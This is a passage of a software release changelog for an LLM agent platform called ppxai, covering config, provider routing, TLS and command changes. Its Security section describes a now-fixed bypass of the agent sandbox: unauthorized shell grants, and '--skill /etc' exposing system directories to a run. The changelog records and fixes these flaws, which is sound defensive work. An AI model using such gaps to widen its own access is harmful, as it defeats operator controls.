a capability and closed a defect class rather than shrinking the tree.

### Added — `tools.web_search.order`: the premium search chain is configurable

`tools.web_search.preferred` chose only the FIRST backend; the rest of the
chain was hardcoded (`perplexity → gemini → duckduckgo`). You can now set the
whole sequence:

```json
"tools": { "web_search": { "order": ["gemini", "duckduckgo", "perplexity"] } }
```

Backends you omit are appended in the default order, so a short list means
"try these first", not "only these" — narrowing to one backend is still
`strict`'s job. Unknown ids are reported by `/doctor` and skipped rather than
taking search offline. `preferred` folds into the order as the first choice
rather than being a second mechanism beside it.

The egress allowlist is **derived from the same resolved list**, so a
configured order cannot enumerate a host the chain will never try, nor omit
one it will (debt Item 59's seam).

### Fixed — `web_search` would have broken on 2026-09-27 independently of the provider

`web_search_perplexity` built its **own** `AsyncOpenAI` client hardcoded to
`https://api.perplexity.ai` and `/chat/completions`. Migrating the provider
to the Responses wire would have left this second path dead when the Sonar
chat-completions endpoint retires. It now reads `ModelFacts.wire_protocol`
from the same table the provider uses, so configuring `perplexity/sonar`
moves the tool onto the surviving wire with **no code change**.

The citation change is behavioural, not a parse-site move (measured): on the
Responses wire search is an explicit **tool** — a plain request runs no
search and returns no citations — and results arrive as a `search_results`
output item while the text block's `annotations` stay empty.

### Added (ADR 0012 W3) — Perplexity's Agent fleet, over the Responses wire

**One Perplexity key now reaches Anthropic, OpenAI, Google and xAI models.**
Perplexity serves Sonar over Chat Completions and its Agent fleet over the
OpenAI *Responses* API. Same key, same bill, same price table — so this is
one provider entry whose models pick a wire per request, not a second
provider. The fleet is table data (`anthropic/* · openai/* · google/* ·
xai/* · perplexity/*`); no code branch names a vendor, and a test asserts
that.

Verified live 2026-08-31, end to end through `PerplexityProvider.chat`:
`anthropic/claude-sonnet-5` emitted a native `function_call` for
`read_file(path="/etc/hostname")` with a real `toolu_bdrk_…` id.

**`perplexity/sonar` behaves differently from bare `sonar`.** Measured the
same day: the namespaced ID on the Responses wire accepted a tools array and
called the tool, while bare `sonar` answers 400 *"Tool calling is not
supported for this model"* on Chat Completions. One model, two wires, two
capabilities — which is precisely why capability is a per-model fact.

The live trial failed twice before it passed, both times on this ADR's own
defect shape — a declared value the wire never sees:

- `enable_web_search` was a **required** host attribute that only the OpenAI
  provider had, so the first request from a second host raised
  `AttributeError` inside the handler. Now read with a default, with a fence
  that checks every host attribute the handler reads against a real second
  host.
- `ModelFacts.max_tokens` **could not reach the request**: the handler asked
  `_get_max_tokens()`, which reads config only, so the fleet's budget sat in
  the table while the API rejected every call with *"max_output_tokens is
  required when using Anthropic models"*. One resolver now reads config
  first, then the shipped fact.

Also settled by measurement: `gpt-5.5-pro`'s W2 row was filed **by analogy**
with its siblings; probed 2026-08-31 it answers `404 "This is not a chat
model"` — the same error, verbatim. Every row in the resolved wire table now
rests on an observed response.

### Fixed (ADR 0012 W2) — the wire protocol is finally what routes the request

**Closes debt Item 61.** `api_path` — renamed `ModelFacts.wire_protocol` in
W1 — was declared per model, merged through the config ladder, operator-
overridable and shown by `/provider`, while **nothing routed on it**. Routing
was a hardcoded prefix tuple, re-asked independently at each of four dispatch
sites. Now there is one reader (`_wire_for`), so an operator override reaches
the wire instead of stopping at the resolver.

The two sources had drifted apart, in both directions, on three models —
resolved as decisions rather than by copying one table onto the other:

- **`gpt-5.2-pro`, `gpt-5-pro`** — declared `chat`, routed `responses`. The
  **router** was right: commit `5e1ace2f` added them after OpenAI answered
  *"not a chat model"*. The declared value was never exercised.
- **`gpt-5.3-codex`** — declared `responses`, routed `chat`, because
  `"codex"` is a *prefix*, not a substring. The **profile** was right; codex
  models 404 on Chat Completions. This one had teeth: `oneshot()` has no
  404 auto-fallback, so the gateway path would have failed outright.
- **`gpt-5.5-pro`** — a fourth drift found while fencing the other three:
  reached by *neither* mechanism. Included **by analogy with its siblings and
  not separately probed**, and marked as such in the table and the code.

The Responses wire also moved out of the provider into
`ppxai/engine/providers/wire/` behind a `ProtocolHandler` contract — the
bodies were lifted mechanically and diffed against the originals, and a spy
pins the outgoing `responses.create(**kwargs)`. Two things fell out of the
move: ADR 0006's `assert_wire_blocks_clean` gained its **second** call site
(Item 62 (a) now covers 2 of 3 wires), and the send-path fence widened from
`glob` to `rglob` — a top-level-only scan would have stopped guarding that
path on the very commit that relocated it.

### Changed (BREAKING — ADR 0012) — one per-model fact system, `facts` in config

> ⚠️ **`ppxai-config.json` capability keys moved, no dual-read.** The
> `capabilities` and `tool_calling` blocks are replaced by **`facts`**, and
> a config left at the old keys is **silently ignored**. Run **`/doctor`**:
> it prints the exact old→new mapping, names every partial, misplaced or
> mistyped block, and generates the complete record to paste in. The
> shipped `ppxai-config.example.json` ships migrated. **No API change** —
> `/v1/oneshot` and `/v1/agent/*` keep their exact paths and shapes.

ppxai answered per-model questions with **two** parallel systems —
`ProviderCapabilities` (6 booleans, per provider) and `ModelProfile` /
`ToolCallingProfile` (65 globs, per model) — each with its own table, its
own config keys, its own merge site and its own precedence order. They
overlapped on the question that matters most, `native_tool_calling` versus
`tool_calling.mode`, and **debt Item 43's Layer-2 bug lived exactly in that
seam**: `chat.py` checked `mode` first and short-circuited, so a capability
resolving native never reached the wire.

Three attempts to arbitrate the overlap failed in a row — the last
resolving `sonar` to `native`, reopening Item 43 on the very model that
produced it. The root cause was needing arbitration at all: provider and
model were modelled as two *levels of the same fields*. The measurement
says the domain does not work that way (shipped example config, all 10
providers): endpoint abilities are stated **10× per provider and 0× per
model**, because they are facts about the *service*.

So the records are now **disjoint**:

- **`ProviderCapabilities`** — what the ENDPOINT does (`web_search`,
  `web_fetch`, `weather`, `citations`, `streaming`), reached by
  `get_capabilities()`, which takes **no model argument**.
- **`ModelFacts`** — what a MODEL does (`wire_protocol`, `tool_mode`,
  fallbacks, limits, vision, `restricted_params`, `tier`), reached by
  `get_facts_for_model(model)`.

No field appears on both, so a provider block cannot state a model fact and
a model block cannot state an endpoint fact — **there is nothing to
arbitrate**, and the Item 43 regression becomes structurally impossible
rather than merely tested against. `native_tool_calling` is **deleted**,
not aliased (two spellings of one answer is how the seam bug survived
review); call sites ask `facts.tool_mode != "prompt_based"`.

Deleted rather than wrapped: `config/capabilities.py`,
`get_tool_calling_config()`, `chat.get_effective_profile()`,
`shipped_capabilities_for_model()`, and the AGENTS.md `tool_calling`
parser (measured: zero users across three checkouts). Benchmark tuning
gets a defined home instead — see debt Item 63.

**Two declared behaviour changes**, both fenced in
`tests/test_adr0012_migration_fence.py`; any other difference from
pre-ADR behaviour is a regression:

1. **An unstated endpoint field takes the class default.** `provider_ops`
   built the deployed record with `ProviderCapabilities.from_dict()`, so a
   config `capabilities` block **replaced** the class record and any field
   it omitted fell to `False`. Perplexity's `citations` was `false` in
   every deployment despite the provider declaring `True`. The rule is now
   uniform for both records: shipped row, then stated overrides.
2. **`tool_mode` defaults to `prompt_based` for an unmeasured model.**
   `ToolCallingProfile.mode` defaulted to `native` while
   `native_tool_calling` defaulted to `False` — two systems, opposite
   assumptions. Unifying on the permissive one would have made every model
   absent from both tables tool-capable, silently, through the task-tier
   gate and oneshot enrichment. A model that degrades is recoverable; one
   that answers HTTP 400 is not.

### Fixed (latent) — `supports_vision` was dropped by any config override

`chat.get_effective_profile()` rebuilt `ModelProfile` field by field
whenever an override layer was present and **omitted `supports_vision`**,
so its return value reported `False` for a vision-capable model whenever a
config override of an unrelated field (a `max_tokens`, a
`fallback_on_empty`) existed.

**No user-visible symptom** — the wrong value never reached an image
decision. `get_effective_profile()` had exactly one caller, which read only
the tool-loop fields; every vision reader (`file_preprocessing`, the
`model_supports_vision` AppState field, the `/attach` warning) calls
`model_profiles.supports_vision()` directly, which was unaffected. This was
a trap waiting for the next caller, not a shipped regression. A `replace()`
on a frozen record cannot lose a field, so the shape is gone rather than
patched.

### Fixed — `/provider model info` reported routing nothing acted on

The display re-implemented the capability merge a third time, with its own
layer order and field list — which is how `api_path` came to be shown to
operators while **nothing routed on it** (debt Item 61). It now reports the
resolved `ModelFacts` the send path will actually use, labels each field's
source (`config` / `built-in` / `unmeasured`), and shows `wire_protocol`
in place of the retired `api_path`.

The refusal message for a tool-incapable model had the same shape: it named
models from a per-provider constant the router no longer consulted, and was
**empty for every provider except Perplexity**. It is now derived from the
same resolution the guard used, so the suggestion cannot drift from the
decision and every provider gets one.

### Fixed (latent, opt-in path) — two defects in the `/v1/oneshot` enrichment gate

Both live in `get_effective_oneshot_path()`, whose only callers are
`POST /v1/oneshot` and `/doctor`'s report line — `/task`, `/auto`, the chat
tool loop and the premium `web_search` tool do not consult it. Both
enrichment switches (`execution.run.grounding`, `execution.run.web_search`)
default **off**, so neither defect was reachable without opting in; with
both off the gate answers `closed-book` and the wire is unchanged.

- **Prompt-based models were denied the search loop.** The gate asked the
  send-path question (`tool_mode != "prompt_based"` — "attach a native
  tools array?") instead of its own ("can this model drive a tool loop at
  all?"). Prompt-based tool calling *is* tool calling — `chat.py` parses
  the JSON out of the response text — so `o4-mini`, `gpt-4.1-mini`, `sonar`
  and every local model fell to closed-book with enrichment on. Now
  `can_drive_a_tool_loop()`, a named predicate distinct from the send-path
  test.
- **openai_compat-TYPE providers were denied native grounding.**
  `get_provider_class()` returns `None` for every provider configured by
  name rather than registered (openrouter, nvidia, a vLLM box, an Ollama
  host), so the gate raised and silently concluded "no endpoint record".
  Now resolved the way `provider_ops` does, via `provider_class_for()`.

### Added — `network.ssl.*` config, and one resolver for outbound TLS

TLS verification could previously be configured only through the
`SSL_VERIFY` / `SSL_CERT_FILE` environment variables. It is now also
settable in `ppxai-config.json`:

```json
{ "network": { "ssl": { "verify": true, "cert_file": "/path/to/ca.pem" } } }
```

Precedence is `SSL_VERIFY` → `SSL_CERT_FILE` → `network.ssl.verify` →
`network.ssl.cert_file` → system trust store. Environment wins, so
existing `.env` setups are unchanged.

**Fixed along the way — three inconsistencies between outbound clients.**
The two env vars were read independently at six sites, which had drifted:

- `tools/builtin/web_premium.py` honoured `SSL_VERIFY` but **ignored
  `SSL_CERT_FILE` entirely** (twice), so a custom-CA install silently
  verified against the system store on the premium web-search paths while
  every other client used the bundle.
- Only `tools/builtin/web.py` checked that `SSL_CERT_FILE` **exists**; at
  the provider sites a stale path was handed straight to httpx, turning
  every request into an opaque connection error. A missing bundle now
  falls back to the system store.

All six now call `ppxai/config/tls.py`, and a test fails if any module
reads those env vars directly again.

**Disabled verification is no longer silent.** When certificate checking
is off, startup logs a warning and `/doctor` reports it — including on an
otherwise-clean config, where nothing else would print.

**Review follow-ups (same branch).** Four defects found by code review of
the resolver, fixed before any release carried it:

- **The additive guarantee was false on the `SSL_CERT_FILE` env path.**
  OpenSSL itself honours that env var inside `set_default_verify_paths()`,
  so `create_default_context()` was already narrowed to the bundle
  (measured: 1 root vs 124) and the explicit additive load was a no-op —
  the exact roaming-laptop breakage the resolver exists to prevent, on the
  path `.env.example` documents first. The base context now loads the
  system roots with `SSL_CERT_FILE`/`SSL_CERT_DIR` neutralised, then adds
  the custom CA (env path measured additive: 125 roots).
- **`SSL_VERIFY=true` can now re-enable verification over a config
  `network.ssl.verify: false`** — env is the higher-priority layer in both
  directions, not just for the opt-out spelling. `/doctor`'s reason string
  records the override instead of contradicting the operator.
- **`web_search` (Perplexity) leaked an httpx connection pool per call**:
  `tls_verify()` never returns `True`, so the client was now always
  constructed, and `AsyncOpenAI` never closes a caller-supplied client.
  Wrapped in `async with`, matching the Gemini path.
- **Resolved `SSLContext`s are memoised per policy** (was ~10 ms of OS
  trust-store re-parsing per request at four web.py call sites), and the
  unreachable `verify is True` fast paths at the provider call sites were
  removed. `reset_tls_context_cache()` is for tests; a CA file replaced at
  the same path needs a restart (corrected 2026-09-27: nothing in
  production ever called the reset on config reload).

### Fixed — `response_format` was silently ignored on Gemini

`POST /v1/oneshot` accepts an OpenAI-shaped `response_format`, and every
provider except one forwarded it. The **Gemini** provider accepted the
parameter and dropped it: Gemini uses `generate_content`, which has no such
field, and nothing mapped it onto the equivalent knobs. A caller pinning a
JSON schema got **HTTP 200 with unconstrained output and no error raised
anywhere** — the response merely failed to match the schema it had asked for.

Now mapped onto Gemini's `response_mime_type` / `response_schema`:

- `{"type": "json_object"}` → JSON mime type; the model picks the shape.
- `{"type": "json_schema", "json_schema": {"schema": …}}` → JSON mime type
  plus the schema, run through the existing tool-schema sanitizer (so
  `oneOf`/`allOf`/list-form `type` are handled) and then stripped of
  `additionalProperties`. That last step is required, not cosmetic, and the
  reason is worth knowing: the google-genai SDK's `Schema` model **accepts**
  `additionalProperties`, so nothing fails client-side, but the REST API
  answers `400 INVALID_ARGUMENT — Unknown name "additional_properties" at
  'generation_config.response_schema'`. It appears in virtually every
  OpenAI-generated schema, so this is the common case.
- **Structured output and Google Search grounding coexist.** Only
  function declarations conflict with grounding; `response_mime_type` and
  `response_schema` do not. (A pre-release revision briefly suppressed
  grounding whenever `response_format` was set — that was wrong and never
  shipped in a release.)

Unrecognised `response_format` shapes still degrade to previous behaviour
rather than raising. No wire change: request and response shapes are
untouched, and a capture from the patched tree matches the pre-change
baseline on every `/v1/*` endpoint byte for byte.

Found by a new `scripts/gateway-smoke.py` step that exercises the
structured-output half of `/v1/oneshot`; the plain-text step could not see
it. `--record` on that script now captures each HTTP exchange so a
before/after comparison can evidence the "byte-identical" guarantee instead
of asserting it.

### Removed / Renamed (BREAKING — ADR 0011)

Old names are **removed**, not aliased. Full rationale in [ADR 0011](docs/decisions/0011-command-taxonomy-streamline.md); migration table in [docs/release-notes-v1.19.1.md](docs/release-notes-v1.19.1.md).

| Removed | Use instead |
|---|---|
| `/agent <task>`, `/agent on\|off` | **`/auto`** — same in-session autonomous loop, checkpoint/undo intact |
| `/tools agent` | **`/tools auto`** |
| `/task run "<desc>" …` | **`/task "<desc>" …`** — direct launch; a first token counts as a verb only when followed by a run id (`run_` + 12 hex) or nothing |
| `task show` (canonical) | **`task get`** (`show`/`open` still accepted as aliases) |
| `task ack` (canonical) | **`task collect`** (`ack` still accepted as alias) |
| `/agentrun <task>` | **`/run <prompt>`** — same async one-off, now `kind=oneshot` on the full run gears; **no flags** (the grant is config-decided via `execution.run.web_search`) |
| `/agentruns` | **`/run ls`** — kind-filtered (`/task ls` now shows only task runs too) |

Why: "agent" meant three different things (in-session loop, tool-free background run, sandboxed task tier). After ADR 0011, **`/auto`** is autonomy *in your session*, **`/task`** and **`/run`** are registry runs, and "agent" names only the `/v1/agent/*` platform.

### Security

- **The in-process `/task` path bypassed every task-tier policy gate.** T8b gave the TUIs an in-process route to the same runner the HTTP API drives, and it reached `build_task_runner` without the route's admission checks. Concretely: `ppxaide` could start a tool-capable run while **`execution.task.enabled` was false**; a grant containing **`execute_shell_command`** evaded the server's explicit rejection (shell is the one tool no in-process control can contain — the egress allowlist cannot inspect what `curl` does, and the filesystem seal confines *named path-taking tools* by inspecting their path kwarg, which a shell command string does not have); and **`--skill` values were passed straight through as filesystem read roots**, so `--skill /etc` mounted that directory into the run's read scope under the seal. The suite was fully green throughout — no test drove one request through both paths.

  Fixed at the root rather than per call site: admission now lives in one engine-level boundary, **`ppxai/engine/task_authorizer.py::authorize_task()`**, which every client passes through. The HTTP route is a thin adapter that maps `TaskAuthorizationError` onto `HTTPException` (same statuses, same detail text). `InProcessTaskBackend.launch()` now takes an **`AuthorizedTask`** — the only way to obtain one is to pass the authorizer — and its `extra_read_paths` kwarg is **deleted**, not merely validated: read scope is an *output* of authorization (resolved skill directories confined to `skills_dir`), never a caller input, mirroring the HTTP request model which has no such field.

  Defense in depth: `build_task_runner` now rejects a shell grant **eagerly**, at the single construction site, because resume rebuilds from a *persisted* grant and `spawn_subagent` builds children through the same builder — neither re-authorizes. The tier gate deliberately does **not** move there: that builder is shared with the tool-free tier (`/v1/oneshot`, the enriched `/v1/agent/run` branch), which is documented as always available regardless of `execution.task.enabled`, so gating it would break a stable v1 surface. `InProcessTaskBackend.resume` — the one other admission path — checks the tier explicitly instead.

  Regression fence: `tests/test_task_authorization_parity.py` drives the same request through every admission path and asserts identical refusals, plus that **no run is minted** on refusal. The existing parity harnesses are static source greps and could not have caught this. Reported in `docs/archive/branch-review-v1.19.1.md` (Critical + two of the three High findings).

- **The one-off tier (`/run`) went through a second, weaker admission path.** The in-process `/run` hand-built its authorization result, so it applied none of the HTTP route's rules; the HTTP route in turn held a route-layer copy of the enrichment egress assembly. Both tiers now pass **one** `authorize()`, with the differences between them expressed as **data** (`TierPolicy` rows in `TIERS`) rather than as a second code path: `gated_by`, `grant_source`, `config_grant`, `allows_empty_grant`, `honors_client_fallback`, `validates_provider`, `iterations`. Everything below the grant — shell reject, operator kill-switch, provider validation, egress assembly, ceiling — is shared unconditionally. `AuthorizedTask` now has exactly **one construction site** in the production tree (the `return` inside `authorize()`), which is asserted by a test: a hand-built literal is how the bypass existed in the first place.

  Three defects fell out of the merge, none of them in the review:

  - **`tools.web_search.enabled=false` did not cover `/run`.** The operator kill-switch was a task-tier check, so a config-assembled `{web_search}` grant ran despite an operator's explicit veto. It now applies to every tier.
  - **The in-process `/run` used the chat pane's provider/model.** ADR 0003 §9 makes a sub-agent's provider *per-run injected intent*; a run must resolve it from the request or `execution.default_subagent`, never from the interactive UI. Offering UI context to that tier is now **refused**, not silently dropped — a quiet drop would leave the policy field decorative.
  - **`ONESHOT_SEARCH_ITERATIONS` lived in the route layer** although it is part of the grant that config decides. It is now `TIERS["oneshot"].iterations`; `server/routes/oneshot.py` re-exports it.

  The table is compiled rather than operator-described on purpose: `grant_source` and `allows_empty_grant` decide whether a request can widen its own privileges, so a JSON typo there would be a privilege escalation no test could catch. The capability *switches* stay config (`execution.task.enabled`, `execution.run.web_search`); the *invariants* are code. If tiers ever become operator-describable, the JSON must be narrowing-only against the compiled row — the intersective rule `execution.egress_ceiling` already uses.

### Fixed (agent platform)

- **A transient lifecycle-wiring failure was permanent** (branch-review Medium — the last of the six findings). `configure_task_backend()` set one `_lifecycle_wired` flag *before* attempting both the orphan sweep and the change-hook registration, inside a single `try`. One failure meant every later dispatch returned early — orphaned runs stayed `running` forever and the active-run badge could never light, silently, since the failure logs at debug level. A raising sweep also swallowed the hook in the same call, a second defect the review did not name. The two steps are now tracked separately, each with its own `try`, and marked only **after** success — so each retries until it works while still never running twice (the idempotence promise is pinned by the pre-existing `test_configure_is_idempotent`).

- **`--spec`, `--profile` and `--enrichment` were silent no-ops in the TUIs** while the help text advertised them: the shared grammar parsed them and the dispatcher dropped them. They now flow through the shared authorizer and behave as they do over HTTP.
- **`--provider` / `--model` were parsed then overridden** by the UI's current selection. Precedence is now `flag > spec/skill/profile > UI selection > execution.default_subagent` — a UI selection is this client's default, not a statement about the request, so an explicit flag wins. ⚠️ Visible change if you relied on the UI selection while also typing the flag.
- `--skill` with no `skills_dir` configured now fails with an actionable error instead of silently mounting the path.
- **`/task` with no grant now guides instead of firing a doomed HTTP 422 (Item 57).** A bare `/task "<desc>"` (no `--tools`/`--spec`/`--skill`/`--profile`) is correctly rejected — a tool-capable run must carry an explicit grant — but the web + VSCode clients echoed a raw *"❌ Task rejected: HTTP 422"*, read as an outage. Both clients now short-circuit an empty grant client-side with actionable guidance (add `--tools web_search`, or use `/run` for a tool-free answer); the server 422 message also names the flags a user types.
- **`/task web_search` no longer silently loses live data under a narrowed task egress (Item 59).** With a soft `preferred: perplexity` (no `strict`) and a task allowlist permitting only `api.perplexity.ai`, the shared resolver still enumerated the DuckDuckGo fallback, the AC-2 all-of rule then denied the whole call over the unreachable DDG host, and the model fabricated an answer with a disclaimer. `authorize()` now threads the run's own egress predicate into the resolver, which drops any backend the run can't reach from **both** the candidate chain (`web_premium` reads the same predicate off a per-call `ContextVar`) and the enumerated egress superset. Selection and egress can no longer diverge under a narrowed task allowlist, so `--tools web_search` works over perplexity alone with no `strict` pin required. Pure narrowing — unconfined runs (chat) are unchanged, and a run that allowlists no known backend still fail-closes.
- **rtk (and any shell wrapper) no longer goes permanently silent when its binary isn't on PATH at first check (Item 56).** `WrapperBase.is_available()` memoized `shutil.which` on the first call and never re-checked, so a startup-ordering window where the binary was briefly absent left the wrapper inactive for the whole process lifetime — commands ran raw with no rewrite and no log line (observed in a long-running coder server pod). Negative results are no longer cached; only a positive hit is memoized (a binary found once effectively never disappears mid-process, and `shutil.which` is cheap on the miss path), so a late-arriving binary is picked up on the next call with no external invalidation.

### Config shape (BREAKING — ADR 0010)

The execution-tier keys moved off `tools.agent.*` onto the `execution.*` axis. **There is no dual-read** — the legacy locations are gone, not deprecated, so a stale key is silently ignored and reverts to its default. `/doctor` gained a **`Config shape (ADR 0010)`** section that scans your config *file* and prints the mapping for anything still at an old path (it must read the file: nothing in the code looks at the old locations any more, so a stale key is invisible to the accessors by construction).

| Legacy (ignored) | Use instead |
|---|---|
| `tools.agent.task_tier_enabled` | **`execution.task.enabled`** |
| `tools.agent.sandbox.*` | **`execution.task.sandbox.*`** (sub-fields unchanged) |
| `tools.agent.spawn_consent` | **`execution.task.consent.spawn_consent`** |
| `tools.agent.consent_ttl_s` | **`execution.task.consent.consent_ttl_s`** |
| `tools.agent.result_retention_s` | **`execution.task.budgets.result_retention_s`** |
| `tools.agent.default_subagent` | **`execution.default_subagent`** |

Why: a key describing *whether a tier runs* is not a property of the agent *tool*. `providers.*` say WHO answers, `tools.*` say WHAT each tool is (tier-independently), and `execution.*` says WHERE work runs — so the security surface (tier switch, sandbox, consent, egress ceiling) now reads top-to-bottom in one block instead of being a sub-key of a sub-key of `tools`. `tools.agent.*` keeps only the tool-intrinsic loop knobs (`max_iterations`, `max_tool_iterations`, `max_same_tool_calls`, `context_char_limit`, `min_task_words`, `auto_retry_empty`, `zombie_threshold`).

**`GET /agent/config` changed shape with it** (it returns that config verbatim): the six tier keys are no longer in the response. This is an internal endpoint — not part of the `/v1/*` stability contract — and its only consumer is the bundled VSCode extension, which ships versioned with the server. **Deployment note:** any deployment that pins these keys in a k8s ConfigMap or a checked-in `ppxai-config.json` must rename them in the same window — there is no grace period, and a stale key is silently ignored. `/doctor` prints the mapping. (ppxai-sre was named here in an earlier draft; verified 2026-08-15 to carry no ppxai config keys, so it is unaffected.)

- **Removed: root-level `visualization.*`.** The block was documented as configuring `/show`, but its accessor had **zero** production callers — it was a knob nothing read. Removed from the config loader, the accessor surface, and `ppxai-config.example.json`.
- **Removed: `ApiClient.getAgentConfig()`** (`web/shared/api-client.js`) — defined but never called by the web UI.

### Added

- **Execution profiles + `enrichment`** (ADR 0009 step ③). `execution.profiles.<name>` is an AgentSpec-shaped mapping (same fields and normalizer as a `--spec` file); a run selects one with `--profile <name>` (web + VSCode `/task`) or `"profile"` on `POST /v1/agent/task`. Precedence `request > spec > skills > profile > default_subagent`; list fields (`tools`, `network`) **replace, never union**, so a more specific layer can genuinely narrow a grant (skills still union theirs in — mounting capability is their purpose). **`enrichment: true|false`** is first-class and tri-state (absent = inherit): effective-true derives `web_search` plus the full backend-superset egress baseline once, after resolution; a more specific explicit `tools` list omitting `web_search` under effective enrichment is a pre-start **400 naming both layers**, never a silent closed-book "enriched" run. `--enrichment on|off` is also a per-run `/task` flag.
- **`execution.egress_ceiling`** — deployment-wide egress cap, config-only, intersective, unset = no cap. Applied where every run's allowlist is assembled (`/task`, `/run`, the `/v1/oneshot` facade). An enriched run whose ceiling strips **every** search backend fails pre-start (400 naming the stripped hosts); a malformed ceiling is a loud 400, never a silent no-cap.
- **Enriched `/v1/oneshot`** (ADR 0009 step ①, default off). Two independent switches under `execution.run.*`, both default **off** — off/off is byte-identical to v1.19.0 and air-gap-safe with a local provider. `execution.run.grounding` selects provider-native search (Gemini grounding, Perplexity Sonar) and supersedes `tools.web_search.oneshot_grounding` (still honored via dual-read). `execution.run.web_search` gives the model exactly one tool, `web_search`, and executes the request as an auditable `kind=oneshot` registry run; the response gains an additive `grounding` field (`searched`, `queries`, `backend`, `search_cost`, `run_id`). Native wins when both are on (never double retrieval). Exists so **local models get context enrichment**. Per-combination behavior table in [api-gateway.md](docs/api-gateway.md); `/doctor` reports the effective path per configured model. Revises ADR 0004's "no tool loop in oneshot" (opt-in, perimeter preserved).
- **`execution.collect`** — one global key for the `/run` + `/task` families (default **`yes`**, the shipped T6 behavior). **`auto`**: a finished run merges its result into the active session automatically (runs auto-finalize; the watching client merges once, on completion — reopening an old run never re-merges). **`yes`**: the run holds its result (📬) until you collect it, and *collect now = finalize + merge*, so the model sees it on your next turn. **`no`**: collect is impossible — the Collect button renders disabled with an enable hint, the `collect` verb warns, and no merge path exists. Merge is **plain**: the run enters the conversation as an ordinary user(task) → assistant(result) exchange, no provenance tagging. (The pair shape is deliberate — session alternation-fixing silently drops a lone leading assistant message and collapses same-role neighbors, so a single-message merge could vanish from the next provider request; caught in the live trial.) New wiring: `GET /config/execution` and `POST /sessions/merge-run-result` (owner-guarded for remote callers; loopback keeps the UI exemption's on-the-host trust basis).
- **Per-tool egress baselines** (ADR 0009 step ②). `tools.<tool>.egress` — operator-declared hosts merged into any run that *grants* that tool (task tier + oneshot facade). Generalizes the old web_search-only `task_default_allow` (dual-read). Retires debt Item 52.
- **User-configurable default `/task` grant** (`execution.task.default_grant`, Item 58). An AgentSpec-shaped `{tools?, network?, budget?}` that seeds a bare `/task "<desc>"` so a user can declare "these are the tools I normally want" and their environment just works — instead of every bare task 422-ing for a missing grant. A **new precedence layer**, not a new power: it slots *below* an explicit request/spec/skill/profile and *above* the built-in empty default, and the resolved grant — whatever its source — still passes every unchanged clamp (shell rejected, egress intersected with `execution.egress_ceiling`, tool kill-switches, provider validation, child ⊆ parent for spawns), so it can never escalate capability past the operator's envelope. `execution.task.allow_user_default` (operator bool, default true) disables it entirely for a locked-down deployment (fail-closed — a bare task keeps 422-ing). An explicit `--tools`/`--profile` still wins (replace/narrow). Coder baseline example: `default_grant.tools = ["web_search"]`.
- **`/task` and `/run` in the Rich and Textual TUIs (T8b — the port is done).** Both commands existed only in `web/shared/commands.js` and were deliberately absent from `CommandFactory`, because the TUIs have no channel to a `ppxai-server`. The transport question in `plan-task-command-sequencing.md` §T8b resolved in favour of **embed**: `build_task_runner` was extracted to `ppxai/engine/task_runner.py`, `ppxai/engine/task_backend.py` drives the same registry and the same sandbox in-process, and the TUIs became peers of the HTTP clients rather than a second implementation of them. **Gating is per VERB on a capability, not per client on a name** — `launch` and `resume` schedule an `asyncio.Task` and need a live event loop; `ls`/`get`/`watch`/`cancel`/`collect`/`respond` are synchronous registry operations. So **Textual has the full set** and **Rich has everything except `launch`/`resume`**, with a message naming the reason instead of the command being absent (reads as "unknown command") or present and silently minting runs that never advance. Asking `asyncio.get_running_loop()` asks the actual requirement rather than a proxy for it, so Rich starts working the moment its blocking-prompt main-loop question is settled, with no change to `/task`. Textual also gained a parked-run consent screen (one prompt per park token; Escape defers rather than denies) and a focus opt-out so `/task ls` does not steal the cursor.
- **Live web-app E2E suite** (`tests/e2e/live-app.spec.ts`). Every other spec in that directory drives a static `file://` harness; this one runs the REAL web UI against a REAL `ppxai-server`, covering the wiring harnesses can't see — command-envelope round-trips, SSE, and the AppState-driven badges. Opt-in via `npm run test:live` (starts the working-tree server, not the installed binary); `PPXAI_E2E_PROVIDER=<name>` enables the LLM-dependent steps, which otherwise skip.
- Run audit: `tool_call` events carry a truncated args snapshot, and a `run_usage` event records per-run tokens + tool cost + backend.

### Changed

- **Every `/v1/oneshot` is now a registry run.** The plain (non-enriched) path executes as a real `kind=oneshot` registry run, exactly like the enriched facade and `/v1/agent/run` — the direct non-registry code path is **deleted**, so the whole one-off tier has one execution path. **The wire contract is unchanged** (same request, same response envelope byte-for-byte, same 502 error contract on provider failure — gateway-smoke 6/6 against the live server). Around it: every oneshot call now leaves an auditable record in `~/.ppxai/runs/<id>/` and appears in `/run ls` (status `completed` — a plain oneshot never holds; the HTTP response *is* the collect), subject to the standard retention reaper; a client disconnect cancels the run cooperatively instead of abandoning the provider call; and native grounding rides along by construction, since the run's provider is built through the same construction site that applies `execution.run.grounding`.
- **`tools.web_search.preferred` is now an ORDERING, not a pin** (ADR 0009 step ④). ⚠️ **Behavior change for existing configs.** A concrete `preferred` (`"perplexity"` / `"gemini"` / `"duckduckgo"`) used to be a hard pin: no cross-backend fallback, egress narrowed to that backend. It now means *first-choice-then-fall-back* — the chain stays live and the egress set is the full backend superset, i.e. **egress widens on upgrade**. To keep the old pin, add **`strict: true`** in the *same scope* as `preferred`. The two resolve **together, as one scoped tuple**: the provider block (`providers.<name>.web_search`) owns both fields iff it states `preferred`, otherwise the global block does; a per-provider `strict` without a per-provider `preferred` is a dead key. `/doctor` reports the resolved tuple per scope and flags a concrete `preferred` without `strict`, a dead per-provider `strict`, and `strict` combined with enrichment (legal, but one backend outage returns the run to closed-book).
- One shared backend resolver now feeds **both** the call-time search chain and the AC-2 egress enumeration — they previously read config differently, so a per-provider override could select one backend while egress narrowed to another. Provider context is threaded through `NetworkPolicy` into `tool_targets`, so per-provider tuples resolve identically at both sites. Fallback ordering is honest now: a failed `preferred=gemini` tries perplexity before DuckDuckGo (previously it skipped straight to DDG).
- `POST /v1/agent/run` (in-development surface, not the frozen `/v1/oneshot`): runs are stamped `kind=oneshot`; a successful run now **holds** its result (`completed_pending_ack`) until collected, like `/task`; and the loopback auth exemption applies **only while `execution.run.web_search` is off** — once the config grants web_search, the endpoint is a capability and requires a bearer even from localhost.
- `get_weather` is now https-only; the plain-http wttr.in fallback that made it un-allowlistable is removed.
- `scripts/gateway-smoke.py` updated to the collect contract it had missed: under `execution.collect: "yes"` (default) a `/v1/agent/run` result is held, so the smoke now acks it to `finalized` (and accepts straight-`completed` under `auto`/`no`). It also passes `--port` through to the server it spawns.

### Fixed

